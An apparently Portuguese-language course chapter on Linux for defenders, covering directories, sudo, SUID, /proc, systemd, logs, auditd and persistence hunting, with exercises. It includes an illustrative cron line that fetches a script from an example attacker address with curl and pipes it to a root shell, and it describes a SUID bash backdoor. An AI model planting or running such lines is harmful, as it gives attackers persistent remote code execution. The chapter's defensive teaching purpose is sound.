---
title: Linux para defensores
description: "Como um servidor Linux funciona por dentro, explicado para quem defende: distribuições, hierarquia de diretórios, usuários, sudo, permissões especiais, processos, serviços do systemd e onde ficam os registros do que acontece (logs, journal e auditd). Depois, as proteções do sistema e as formas como atacantes tentam continuar escondidos."
nivel: intermediario
prerequisitos:
  - computacao/sistemas-operacionais
  - fundamentos/identidade-e-autenticacao
sidebar:
  order: 4
---

**Em poucas palavras:** o Linux roda a maior parte dos servidores da internet, das máquinas na nuvem, dos contêineres e de muitos equipamentos de rede. Na Hanabi Pay, a API de pagamentos, o proxy, o SIEM e o site público são Linux. Este capítulo mostra o Linux pela ótica de quem investiga: onde ficam as configurações e os registros, como usuários e permissões funcionam, como ler uma linha de log de SSH e uma de auditd, e onde atacantes costumam se esconder. Todos os comandos vêm explicados, com saída de exemplo. Se a linha de comando ainda for novidade, leia antes a seção sobre ela em [Sistemas operacionais](/computacao/sistemas-operacionais/).

## Por que o Linux importa

Servidores Linux costumam ser expostos à internet, executar as aplicações mais valiosas da empresa e ser administrados por SSH, sem interface gráfica. Um atacante que entra num deles, por uma falha na aplicação web ou por uma senha de SSH adivinhada, ganha um ponto de apoio estável, muitas vezes menos vigiado que as estações Windows, que costumam ter EDR.

### Distribuições: por que os caminhos mudam

"Linux" é, a rigor, o núcleo do sistema. O que se instala é uma **distribuição**: o núcleo mais um conjunto de programas, um gerenciador de pacotes e escolhas de configuração. As duas famílias mais comuns em empresas:

| Família | Exemplos | Gerenciador de pacotes | Log de autenticação |
|---|---|---|---|
| **Debian** | Debian, Ubuntu | `apt` | `/var/log/auth.log` |
| **Red Hat** | Red Hat Enterprise Linux, Rocky, AlmaLinux, Fedora | `dnf` | `/var/log/secure` |

Por isso a mesma pergunta ("quem fez login?") tem respostas em arquivos diferentes conforme o servidor. O `SRV-API01` da Hanabi Pay é Ubuntu Server 24.04, da família Debian.

## Como o Linux inicia

- **Boot:** firmware → GRUB → kernel → `systemd` (PID 1).
- O **GRUB** é o carregador de inicialização: ele carrega o núcleo.
- O **systemd** é o primeiro processo, com PID 1. Ele inicia e vigia todos os serviços, monta os discos, configura a rede e mantém o **journal**, o registro central de logs. Quase todos os processos do sistema descendem dele.

## A árvore de diretórios

No Linux, tudo fica numa única árvore que começa em `/`, inclusive discos, dispositivos e informações do próprio núcleo. Os diretórios que mais importam para quem investiga:

| Diretório | Conteúdo | Por que importa |
|---|---|---|
| `/etc` | Configuração do sistema e dos serviços, em arquivos de texto | Usuários (`/etc/passwd`), permissões de `sudo`, serviços, agendamentos |
| `/var/log` | Logs | A primeira parada de uma investigação |
| `/home/<usuário>` e `/root` | Pastas dos usuários e do root | Histórico de comandos, chaves SSH, arquivos de inicialização do shell |
| `/tmp` e `/dev/shm` | Áreas temporárias, graváveis por todos | Preferidas por malware: qualquer processo pode gravar e executar ali. `/dev/shm` fica na memória e some ao reiniciar |
| `/proc` | Estado dos processos e do núcleo em tempo real (não está em disco) | Mostra o executável real, a linha de comando e as conexões de cada processo |
| `/usr/bin`, `/usr/sbin` | Programas do sistema | Um atacante pode substituí-los por versões alteradas |
| `/opt`, `/srv` | Aplicações de terceiros e dados de serviços | Onde fica a API da Hanabi Pay (`/opt/hanabi`) |
| `/etc/systemd/system`, `/etc/cron.*` | Serviços e agendamentos | Locais clássicos de persistência |

## Usuários, grupos e sudo

As contas ficam em `/etc/passwd`, um arquivo de texto legível por todos (as senhas ficam à parte, em `/etc/shadow`, como você viu em [Identidade e autenticação](/fundamentos/identidade-e-autenticacao/)). Uma linha:

```text
rafael:x:1001:1001:Rafael Lima:/home/rafael:/bin/bash
```

| Campo | Valor | Significado |
|---|---|---|
| 1 | `rafael` | Nome do usuário |
| 2 | `x` | A senha está em `/etc/shadow` |
| 3 | `1001` | **UID**, o identificador do usuário |
| 4 | `1001` | GID, o identificador do grupo principal |
| 5 | `Rafael Lima` | Descrição |
| 6 | `/home/rafael` | Pasta pessoal |
| 7 | `/bin/bash` | Shell iniciado no login. `/usr/sbin/nologin` impede login interativo, o que é o correto para contas de serviço |

**O que procurar:** qualquer conta, além do root, com **UID 0** tem os mesmos poderes do root, e é uma técnica conhecida de persistência. Uma conta de serviço com um shell de verdade (`/bin/bash`) também merece atenção.

### sudo: privilégio sob demanda

Em vez de entrar como root, administradores usam o **`sudo`** (_superuser do_): executa **um** comando como root, depois de confirmar a senha do próprio usuário, e **registra** quem executou o quê. Quem pode usar o `sudo`, e para quais comandos, é definido em `/etc/sudoers` e em `/etc/sudoers.d/`.

Regras amplas demais são um caminho de escalação de privilégio. Permitir que um usuário rode `sudo vim` ou `sudo find`, por exemplo, permite abrir um shell de root a partir desses programas. O projeto [GTFOBins](https://gtfobins.github.io/) cataloga essas brechas para centenas de programas.

## Permissões especiais: SUID, SGID e sticky

Você já sabe ler `rwx` para dono, grupo e outros ([Sistemas operacionais](/computacao/sistemas-operacionais/)). O Linux tem três bits especiais:

| Bit | Aparece como | Efeito |
|---|---|---|
| **SUID** (_set user ID_) | `s` no lugar do `x` do dono: `-rwsr-xr-x` | O programa roda com os privilégios **do dono do arquivo**, não de quem o executou |
| **SGID** (_set group ID_) | `s` no lugar do `x` do grupo | Roda com os privilégios do grupo do arquivo; em diretórios, os arquivos criados herdam o grupo |
| **Sticky** | `t` no fim: `drwxrwxrwt` | Num diretório, só o dono de cada arquivo pode apagá-lo. É o caso do `/tmp` |

**Por que o SUID existe:** o programa `passwd`, que troca senhas, precisa gravar em `/etc/shadow`, que só o root pode alterar. Ele é SUID root, então qualquer usuário o executa com os privilégios do root, mas o programa só deixa cada um trocar a própria senha.

**Por que ele é perigoso:** um programa SUID root com uma falha, ou um programa que permite executar comandos (como um editor ou um interpretador), entrega privilégio de root a qualquer usuário. Binários SUID inesperados são um caminho clássico de escalada de privilégio, e criar um é uma forma de persistência.

**Problema:** listar todos os programas SUID do servidor, para comparar com o que é esperado.

```bash
find / -perm -4000 -type f 2>/dev/null     # lista binários SUID
```

| Parte | Significado |
|---|---|
| `find /` | Procura a partir da raiz, em toda a árvore |
| `-perm -4000` | Arquivos com o bit SUID ligado (4000 é o valor numérico do SUID; o `-` significa "pelo menos esses bits") |
| `-type f` | Só arquivos comuns, não diretórios |
| `2>/dev/null` | Descarta as mensagens de erro (por exemplo, "permissão negada" em `/proc`) enviando a saída de erro para o "lixo" do sistema |

Saída de exemplo, encurtada:

```text
/usr/bin/passwd
/usr/bin/sudo
/usr/bin/su
/usr/bin/mount
/tmp/.cache/bash
```

**Interpretação:** os quatro primeiros são esperados num Ubuntu. Um `bash` com SUID dentro de `/tmp/.cache` (uma pasta oculta, pelo ponto no início do nome) é uma porta dos fundos clássica: quem executar esse arquivo com a opção `-p` ganha um shell de root. A melhor forma de saber o que é "esperado" é comparar com um servidor recém-instalado da mesma versão.

## Processos e o diretório /proc

Para cada processo em execução existe uma pasta `/proc/<PID>/` com informações dele, geradas pelo núcleo na hora:

| Caminho | Conteúdo |
|---|---|
| `/proc/<PID>/exe` | Um atalho para o executável real do processo |
| `/proc/<PID>/cmdline` | A linha de comando completa |
| `/proc/<PID>/cwd` | O diretório de trabalho do processo |
| `/proc/<PID>/environ` | As variáveis de ambiente |

**Por que isso importa:** um malware pode apagar o próprio arquivo do disco depois de iniciar, para dificultar a análise. Enquanto o processo estiver vivo, o executável continua acessível por `/proc/<PID>/exe`, e o `ls` mostra `(deleted)` ao lado do caminho:

```bash
ls -l /proc/23817/exe
```

```text
lrwxrwxrwx 1 www-data www-data 0 dez 13 03:25 /proc/23817/exe -> /tmp/.x/kworker (deleted)
```

Um processo do usuário do servidor web (`www-data`) rodando um executável apagado de `/tmp`, com o nome de um processo do núcleo (`kworker`), é uma combinação muito suspeita. Antes de encerrar o processo, copie o executável para análise com `cp /proc/23817/exe /caminho/seguro/amostra`.

## Serviços e agendamentos

O systemd gerencia os serviços por meio de arquivos de **unidade** (_unit files_). Um serviço da Hanabi Pay:

```ini
# /etc/systemd/system/hanabi-api.service
[Unit]
Description=API de pagamentos da Hanabi Pay

[Service]
User=hanabi
ExecStart=/opt/hanabi/api-server --port 8443
Restart=always

[Install]
WantedBy=multi-user.target
```

`ExecStart` é o que será executado; `User`, com qual conta; `WantedBy=multi-user.target`, que ele inicia no boot. Um atacante cria um arquivo igual a este, apontando para o próprio programa, e ganha persistência que sobrevive a reinícios.

**Problema:** ver quais serviços estão rodando agora.

```bash
systemctl list-units --type=service --state=running
```

`systemctl` controla o systemd; `list-units` lista unidades; os filtros mostram só serviços em execução. Compare com a lista esperada do servidor e investigue nomes que imitam serviços do sistema (`dbus-helper`, `systemd-updater`).

Para agendamentos, o **cron** executa comandos em horários definidos, com uma sintaxe de cinco campos (minuto, hora, dia do mês, mês, dia da semana):

```text
*/5 * * * * root curl -s http://203.0.113.90/u.sh | sh
```

Essa linha, num `/etc/crontab`, baixaria e executaria um script a cada 5 minutos como root: um padrão típico de mineradores de criptomoedas e de malwares que se reinstalam sozinhos.

## Os logs do Linux

### Onde ficam

O Linux tem dois sistemas de log que convivem:

- O **syslog** tradicional, hoje normalmente o **rsyslog**, grava arquivos de texto em `/var/log`.
- O **journal** do systemd guarda os logs em formato binário, consultados com o comando `journalctl`.

Algumas distribuições usam os dois; outras, como o Debian a partir da versão 12, instalam só o journal por padrão.

| Fonte | Conteúdo |
|---|---|
| `/var/log/auth.log` (Debian/Ubuntu) ou `/var/log/secure` (RHEL) | SSH, `sudo`, PAM |
| `/var/log/syslog` ou `/var/log/messages` | Mensagens gerais |
| `journalctl` | Journal do systemd (em muitas distribuições, a fonte principal) |
| `wtmp` / `btmp` / `lastlog` | Logins bem-sucedidos (`last`), falhos (`lastb`) e último login por usuário |
| `/var/log/audit/audit.log` | Eventos do auditd |

O **PAM** (_Pluggable Authentication Modules_) é a camada que o Linux usa para autenticar usuários em vários serviços (login, SSH, `sudo`), e por isso aparece em muitas linhas do log de autenticação.

### Anatomia de uma linha de log de SSH

No `SRV-API01`, o arquivo `/var/log/auth.log` traz linhas como estas:

```text
2026-12-13T03:14:07.512331+00:00 SRV-API01 sshd[5123]: Failed password for invalid user admin from 203.0.113.77 port 52144 ssh2
2026-12-13T09:02:18.004127+00:00 SRV-API01 sshd[5190]: Accepted publickey for rafael from 10.20.30.7 port 51522 ssh2: ED25519 SHA256:mU2k...
2026-12-13T09:05:40.880014+00:00 SRV-API01 sudo:   rafael : TTY=pts/0 ; PWD=/home/rafael ; USER=root ; COMMAND=/usr/bin/systemctl restart hanabi-api
```

*(Linhas fictícias. O Ubuntu atual grava a data em formato ISO 8601 com fuso; versões mais antigas usam o formato tradicional `Dec 13 03:14:07`, sem ano nem fuso.)*

Desmontando a primeira linha:

| Trecho | Significado |
|---|---|
| `2026-12-13T03:14:07.512331+00:00` | Data e hora, com microssegundos e fuso (UTC) |
| `SRV-API01` | O servidor que gerou a linha |
| `sshd[5123]` | O programa (o servidor SSH) e o PID do processo |
| `Failed password` | Senha incorreta |
| `for invalid user admin` | O usuário `admin` **nem existe** neste servidor |
| `from 203.0.113.77 port 52144` | IP e porta de origem |
| `ssh2` | Versão do protocolo |

As outras duas mostram o Rafael entrando **com chave pública** (sem senha, o recomendado) a partir da estação dele e, três minutos depois, usando o `sudo` para reiniciar a API. Repare que o `sudo` registra o usuário real (`rafael`), o terminal, a pasta e o comando exato.

**O que concluir da primeira linha:** alguém na internet tentou entrar como `admin`, um nome genérico típico de robôs que varrem a internet. **O que não concluir:** que houve invasão. Uma linha de falha prova uma tentativa. O que preocuparia seria uma sequência de falhas **seguida de um `Accepted`** vindo da mesma origem.

### Consultar o journal e os logins

```bash
journalctl -u ssh --since "1 hour ago"     # serviço "ssh" no Debian; "sshd" no RHEL
last -a | head                             # últimos logins com origem
```

| Comando | Parte | Significado |
|---|---|---|
| `journalctl` | `-u ssh` | Só as mensagens da unidade (serviço) `ssh` |
| | `--since "1 hour ago"` | Só da última hora. Aceita também datas: `--since "2026-12-13 03:00"` |
| `last` | `-a` | Mostra a origem (host ou IP) na última coluna |
| | `\| head` | Só as 10 primeiras linhas, os logins mais recentes |

Saída de exemplo do `last -a`:

```text
rafael   pts/0        Sun Dec 13 09:02   still logged in    10.20.30.7
rafael   pts/0        Sat Dec 12 17:40 - 18:15  (00:35)     10.20.30.7
reboot   system boot  Sat Dec 12 06:00   still running      6.8.0-49-generic
```

O `last` lê o arquivo binário `/var/log/wtmp`. Uma sessão de um usuário que não deveria acessar o servidor, ou um login vindo de um IP externo, salta aos olhos. O `lastb` faz o mesmo para as tentativas falhas (arquivo `btmp`), e exige root.

## auditd: registrar o que o núcleo vê

### O problema

Os logs comuns registram o que cada programa decide registrar. Um atacante que edita um arquivo de configuração com um editor de texto não deixa rastro nenhum no `auth.log`. Para saber **quem alterou `/etc/sudoers`**, é preciso observar o núcleo.

### O que é

O **auditd** é o serviço de auditoria do Linux: ele registra chamadas de sistema e acessos a arquivos sensíveis, segundo regras definidas pelo administrador. Exemplos de regras, normalmente em `/etc/audit/rules.d/`:

```bash
-w /etc/passwd -p wa -k identidade                 # escrita/alteração de atributos
-w /etc/sudoers -p wa -k identidade
-a always,exit -F arch=b64 -S execve -k execucao   # toda execução de programa (gera volume alto)
```

| Parte | Significado |
|---|---|
| `-w /etc/passwd` | Vigiar (_watch_) este arquivo |
| `-p wa` | Registrar escrita (`w`) e mudança de atributos (`a`), como permissões e dono |
| `-k identidade` | Uma etiqueta (_key_) para encontrar esses registros depois |
| `-a always,exit` | Registrar sempre, na saída da chamada de sistema |
| `-F arch=b64` | Para programas de 64 bits |
| `-S execve` | A chamada de sistema `execve`, usada para executar qualquer programa |

### Consultar

```bash
ausearch -k identidade -i
```

`ausearch` busca no log de auditoria; `-k` filtra pela etiqueta; `-i` "interpreta" os números, trocando UIDs por nomes e códigos por palavras. Saída de exemplo, encurtada:

```text
type=PROCTITLE msg=audit(13/12/2026 03:20:11.402:8812) : proctitle=vim /etc/sudoers
type=PATH msg=audit(13/12/2026 03:20:11.402:8812) : item=0 name=/etc/sudoers inode=1311 ...
type=SYSCALL msg=audit(13/12/2026 03:20:11.402:8812) : arch=x86_64 syscall=openat success=yes ... auid=hanabi uid=root ... comm=vim exe=/usr/bin/vim key=identidade
```

Um evento do auditd é formado por várias linhas com o **mesmo identificador** (`8812`). Os campos que mais importam:

| Campo | Significado |
|---|---|
| `proctitle` | A linha de comando: `vim /etc/sudoers` |
| `name` | O arquivo acessado |
| `uid=root` | Com qual usuário o processo rodava no momento |
| `auid=hanabi` | O **usuário de auditoria**: quem fez o login original. Ele não muda com `sudo` ou `su` |
| `exe` | O executável |
| `key` | A etiqueta da regra que gerou o registro |

**Interpretação:** às 3h20, alguém que fez login como `hanabi`, a conta de serviço da API, que nem deveria ter login interativo, virou root e abriu o arquivo de permissões do `sudo` para edição. É um indicador fortíssimo de comprometimento. O campo `auid` é o que permite essa conclusão, mesmo depois da troca para root.

Agentes como o Elastic Agent (integração Auditd Manager) e o osquery coletam esses eventos para o SIEM. Regras amplas, como registrar todo `execve`, geram muito volume: comece pelos arquivos e comandos mais sensíveis.

## Proteções

- **SELinux / AppArmor:** controle de acesso mandatório (MAC) via Linux Security Modules. Além das permissões normais, uma política define o que cada programa pode fazer: mesmo que o servidor web seja invadido, ele não consegue ler arquivos fora dos que a política permite. O SELinux é o padrão na família Red Hat; o AppArmor, no Ubuntu. Desativar um deles é um sinal de alerta.
- **Firewall:** `nftables` (sucessor do `iptables`), configurado direto ou por ferramentas como `ufw` (Ubuntu) e `firewalld` (Red Hat).
- **Containers:** namespaces, cgroups, seccomp e capabilities. Os **namespaces** dão a cada contêiner a sua própria visão de processos, rede e arquivos; os **cgroups** limitam CPU e memória; o **seccomp** restringe as chamadas de sistema permitidas; e as **capabilities** dividem os poderes do root em pedaços menores. Containers privilegiados anulam boa parte do isolamento.

## Persistência e ataques comuns

| Técnica | Onde olhar |
|---|---|
| Força bruta SSH | `auth.log`/journal: muitas falhas da mesma origem, seguidas de sucesso |
| Chaves SSH plantadas | `~/.ssh/authorized_keys` de todos os usuários, inclusive root |
| Cron | `/etc/crontab`, `/etc/cron.*`, `/var/spool/cron` |
| Serviços e timers systemd | `/etc/systemd/system`, `~/.config/systemd/user` |
| Hijack de bibliotecas | `/etc/ld.so.preload`, variável `LD_PRELOAD` |
| Shell de usuário | `.bashrc`, `.profile`, `/etc/profile.d` |
| Rootkits | módulos de kernel (`lsmod`), divergência entre `ps` e `/proc`; `rkhunter` e `chkrootkit` ajudam, mas não são definitivos |
| Adulteração de logs | lacunas no tempo, `wtmp` truncado, journal rotacionado fora do padrão |

Duas dessas técnicas merecem explicação:

- **Chaves SSH plantadas:** o arquivo `authorized_keys` lista as chaves públicas autorizadas a entrar numa conta sem senha. Um atacante que acrescenta a própria chave ali entra quando quiser, mesmo depois de as senhas serem trocadas. Para revisar: `sudo find / -name authorized_keys -path '*/.ssh/*' 2>/dev/null -exec ls -l {} \;` lista todos esses arquivos, com dono e data de modificação.
- **Hijack de bibliotecas:** programas carregam bibliotecas compartilhadas ao iniciar. O arquivo `/etc/ld.so.preload` e a variável `LD_PRELOAD` forçam o carregamento de uma biblioteca **antes** de todas as outras, em todo programa. Rootkits de espaço de usuário usam isso para esconder arquivos e processos de comandos como `ls` e `ps`. Em quase todo servidor, `/etc/ld.so.preload` simplesmente não existe.

## Ferramentas de análise rápida

```bash
ss -tulpn                       # portas abertas e processos donos
ps -eo pid,ppid,user,lstart,cmd --forest
ls -l /proc/<PID>/exe           # binário real de um processo (mostra "(deleted)" se foi apagado do disco)
sha256sum arquivo               # hash para consulta em threat intel
strings -n 8 arquivo | less     # texto legível em binários
ldd binario                     # bibliotecas dinâmicas (só em binário confiável: ldd pode executar código)
```

| Comando | O que responde | Detalhes |
|---|---|---|
| `ss -tulpn` | Que portas estão abertas e qual processo escuta cada uma? | TCP (`-t`), UDP (`-u`), só as que escutam (`-l`), com processo (`-p`), sem traduzir nomes (`-n`). Explicado em [Modelos de camadas e protocolos](/redes/modelos-e-protocolos/) |
| `ps -eo ... --forest` | O que está rodando, quem é o pai, quem é o dono, **desde quando**? | `lstart` mostra a data e hora de início, útil para ligar um processo a um evento |
| `ls -l /proc/<PID>/exe` | Qual é o executável real? | Detecta executáveis apagados e nomes falsos |
| `sha256sum` | Qual é a impressão digital do arquivo? | Para pesquisar em threat intel ([Dados, codificação e hashes](/computacao/dados-e-codificacao/)) |
| `strings -n 8` | Que textos legíveis existem dentro de um binário? | `-n 8` mostra só sequências com 8 ou mais caracteres; revela URLs, IPs e mensagens. Por padrão, só ASCII |
| `ldd` | Quais bibliotecas um programa carrega? | Nunca em binário suspeito: o `ldd` pode executar o próprio programa |

:::caution
Num host comprometido, as ferramentas do próprio sistema podem ter sido substituídas. Em incidentes reais, prefira binários confiáveis trazidos de fora ou coleta com agente forense.
:::

## Exercícios

1. Em qual arquivo você procura os logins por SSH num Ubuntu? E num Rocky Linux? E se o arquivo não existir?
2. A linha `backup:x:0:0::/home/backup:/bin/bash` aparece em `/etc/passwd`. O que há de errado?
3. Por que o `/tmp` e o `/dev/shm` são preferidos por malware? O que o sticky bit do `/tmp` impede e o que ele não impede?
4. Um log mostra 300 linhas `Failed password for root from 203.0.113.77` e, em seguida, `Accepted password for root from 203.0.113.77`. O que isso indica, e quais configurações teriam evitado o problema?
5. No auditd, por que o campo `auid` é mais útil que o `uid` para saber quem fez algo?
6. Por que não se deve rodar `ldd` num binário suspeito?

<details>
<summary>Respostas comentadas</summary>

1. No Ubuntu, `/var/log/auth.log`; no Rocky Linux (família Red Hat), `/var/log/secure`. Se o arquivo não existir, o sistema provavelmente usa só o journal: consulte com `journalctl -u ssh` (ou `-u sshd`).
2. A conta `backup` tem **UID 0**, ou seja, poderes de root, e um shell interativo. Fora o próprio root, nenhuma conta deveria ter UID 0. É uma técnica clássica de persistência para manter acesso de root com outro nome.
3. Porque qualquer usuário, inclusive o de um serviço invadido, pode gravar e executar arquivos ali; o `/dev/shm` ainda fica só na memória e some ao reiniciar, levando as evidências. O sticky bit impede que um usuário **apague ou renomeie** arquivos de outro, mas não impede ninguém de **criar e executar** os próprios arquivos.
4. Uma **força bruta bem-sucedida**: o atacante acertou a senha do root depois de 300 tentativas. Teriam evitado: proibir login direto do root por SSH (`PermitRootLogin no`), aceitar só chaves públicas (`PasswordAuthentication no`), limitar quem pode acessar o SSH pelo firewall e usar uma ferramenta de bloqueio automático, como o fail2ban. Agora, o servidor deve ser tratado como comprometido.
5. Porque o `uid` muda quando o usuário vira root com `sudo` ou `su`: aparece `root`. O `auid` guarda a identidade do **login original** e não muda, então mostra qual conta estava por trás da ação feita como root.
6. Porque, em várias versões, o `ldd` funciona executando o programa com uma variável especial, e um binário malicioso pode aproveitar isso para executar código. Para analisar as bibliotecas de um binário suspeito, use ferramentas que só leem o arquivo, como `readelf -d` ou `objdump -p`, numa máquina isolada.

</details>

## Fontes

- Linux man-pages. [passwd(5)](https://man7.org/linux/man-pages/man5/passwd.5.html), [find(1)](https://man7.org/linux/man-pages/man1/find.1.html), [proc(5)](https://man7.org/linux/man-pages/man5/proc.5.html), [ld.so(8)](https://man7.org/linux/man-pages/man8/ld.so.8.html), [ldd(1)](https://man7.org/linux/man-pages/man1/ldd.1.html), [last(1)](https://man7.org/linux/man-pages/man1/last.1.html), [crontab(5)](https://man7.org/linux/man-pages/man5/crontab.5.html), [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html), [namespaces(7)](https://man7.org/linux/man-pages/man7/namespaces.7.html).
- systemd. [journalctl](https://www.freedesktop.org/software/systemd/man/latest/journalctl.html), [systemd.service](https://www.freedesktop.org/software/systemd/man/latest/systemd.service.html) e [systemctl](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html).
- Linux Audit. [auditctl(8)](https://man7.org/linux/man-pages/man8/auditctl.8.html) e [ausearch(8)](https://man7.org/linux/man-pages/man8/ausearch.8.html); Red Hat. [Understanding Audit log files](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/security_hardening/auditing-the-system_security-hardening).
- sudo. [sudoers(5)](https://www.sudo.ws/docs/man/sudoers.man/); OpenSSH. [sshd_config(5)](https://man.openbsd.org/sshd_config).
- Kernel.org. [Linux Security Modules](https://docs.kernel.org/admin-guide/LSM/index.html).
- GTFOBins. [gtfobins.github.io](https://gtfobins.github.io/).
- MITRE ATT&CK. [T1098.004 SSH Authorized Keys](https://attack.mitre.org/techniques/T1098/004/), [T1053.003 Cron](https://attack.mitre.org/techniques/T1053/003/), [T1543.002 Systemd Service](https://attack.mitre.org/techniques/T1543/002/), [T1574.006 Dynamic Linker Hijacking](https://attack.mitre.org/techniques/T1574/006/), [T1548.001 Setuid and Setgid](https://attack.mitre.org/techniques/T1548/001/), [T1110 Brute Force](https://attack.mitre.org/techniques/T1110/).
